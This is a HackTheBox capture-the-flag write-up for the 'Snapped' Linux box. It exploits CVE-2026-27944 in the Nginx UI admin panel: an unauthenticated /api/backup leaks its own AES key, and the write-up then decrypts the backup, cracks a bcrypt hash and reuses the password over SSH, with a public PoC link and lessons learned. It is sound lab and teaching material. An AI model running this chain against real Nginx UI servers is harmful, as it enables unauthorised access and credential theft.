# Snapped — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20CVE%20%7C%20Snapd%20%7C%20LPE-red)
![Status](https://img.shields.io/badge/Status-In%20Progress-yellow)

---

## Overview

Snapped is a **Hard** Linux box (Ubuntu 24.04) from Season 11, built around a static marketing site behind nginx with an exposed **Nginx UI** admin panel. The exploit chain combines two recent CVEs to go from unauthenticated access to full root:

```
Nginx UI /api/backup (unauthenticated) → CVE-2026-27944 (AES key leaked in response header)
  └─► decrypt backup → SQLite database → bcrypt hash → cracked (rockyou.txt)
        └─► credential reuse → SSH as jonathan → user flag
              └─► Privilege Escalation → root  ← (In Progress)
```

> **Note:** This writeup stops at the **User Flag**. The Privilege Escalation / Root Flag section is currently under study and marked as **In Progress** below.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="snapped.htb"
export ADMIN_HOST="admin.snapped.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
```

---

## 1. Recon

```bash
nmap -sCV -p- -T4 "$TARGET_IP"
```

Two ports are open:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://snapped.htb/
```

- **SSH** on 22
- **HTTP** on 80, redirecting to `http://snapped.htb/`

Add the hostname:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

The main site at `snapped.htb` is a static marketing page with no obvious attack surface.

---

## 2. Web Enumeration — Virtual Host Discovery

Since the main domain is quiet, fuzz for virtual hosts:

```bash
ffuf -u "http://$HOST" \
  -H "Host: FUZZ.$HOST" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -ac
```

```text
admin [Status: 200, Size: ...]
```

Add the vhost:

```bash
echo "$TARGET_IP $ADMIN_HOST" | sudo tee -a /etc/hosts
```

Navigating to `http://admin.snapped.htb` reveals the **Nginx UI** admin panel — a third-party web interface for managing Nginx configurations. Default credentials fail, so instead of brute-forcing the login, investigate what the application exposes **before authentication**.

---

## 3. Initial Access — CVE-2026-27944 (Nginx UI Backup Disclosure)

### 3.1 — The Vulnerable Endpoint

Fuzzing the `/api/` path on `admin.snapped.htb` reveals several endpoints returning `200` without authentication:

```bash
feroxbuster -u "http://$ADMIN_HOST/api/" \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -C 500,403,404 -t 30 -d 3
```

```text
/api/install   [200]
/api/backup    [200]
/api/licenses  [200]
```

The **`/api/backup`** endpoint stands out immediately. Fetching it unauthenticated returns a ZIP archive — and the response header leaks everything needed to decrypt it:

```bash
curl -v "http://$ADMIN_HOST/api/backup" -o backup.zip 2>&1 | grep -i "X-Backup-Security"
```

```text
< X-Backup-Security: <BASE64_KEY>:<BASE64_IV>
```

**CVE-2026-27944** — Nginx UI versions before **2.3.3** expose `/api/backup` without authentication, and the `X-Backup-Security` header returns the **AES-256-CBC key and IV** used to encrypt the backup archive. Any unauthenticated attacker who requests the backup also receives everything needed to decrypt it.

### 3.2 — Decrypting the Backup

Convert the leaked key/IV to hex and decrypt the inner archive:

```bash
KEY_HEX=$(echo "<BASE64_KEY>" | base64 -d | xxd -p -c 256)
IV_HEX=$(echo "<BASE64_IV>" | base64 -d | xxd -p -c 256)

mkdir backup && cd backup
unzip ../backup.zip
openssl enc -d -aes-256-cbc -K "$KEY_HEX" -iv "$IV_HEX" -nopad \
  -in nginx-ui.zip -out nginx-ui-decrypted.zip
unzip nginx-ui-decrypted.zip
```

A public PoC can automate the whole process:

```bash
git clone https://github.com/Skynoxk/CVE-2026-27944
cd CVE-2026-27944
python exploit_enhanced.py --target "http://$ADMIN_HOST" --decrypt
```

### 3.3 — Extracting the Hash

The decrypted backup contains the Nginx UI **SQLite database**:

```bash
strings database.db | grep '\$2a\$'
```

```text
$2a$10$8M7JZSRLKdtJpx9YRUNTmODN.PKoBsoGCBi5Z8/WVGO2od9oCSyWq
```

This is a **bcrypt** hash for the user **`jonathan`**.

### 3.4 — Cracking the Hash

```bash
echo '$2a$10$8M7JZSRLKdtJpx9YRUNTmODN.PKoBsoGCBi5Z8/WVGO2od9oCSyWq' > hash.txt
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt --force
```

The password cracks quickly against `rockyou.txt`.

---

## 4. Lateral Movement — SSH as jonathan

The cracked password is reused on the local system account:

```bash
ssh jonathan@"$TARGET_IP"
```

> Password reuse confirmed ✅

---

## 5. User Flag

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 6. Privilege Escalation — Root Flag

> 🚧 **In Progress** — this section is currently under study and will be added once fully verified.

---

## 7. Lessons Learned

- **Encryption without key management is security theater.** Nginx UI encrypted its backup with AES-256 — but then returned the decryption key in the same response header. The encryption provided zero security.
- **Unauthenticated backup endpoints are gold.** A single `GET /api/backup` without credentials leaked the entire application database, configuration files, and SSL private keys.
- **Bcrypt is only as strong as the password.** A `$2a$10$` hash cracked in seconds against `rockyou.txt` — password reuse then bridged the web application to the system account.
- **The box name is a hint.** `Snapped` → `snapd` → the privilege escalation path. Always pay attention to the machine name when it points at a specific subsystem.

---



> 🚧 **In Progress** — Privilege Escalation / Root Flag section is currently under study.
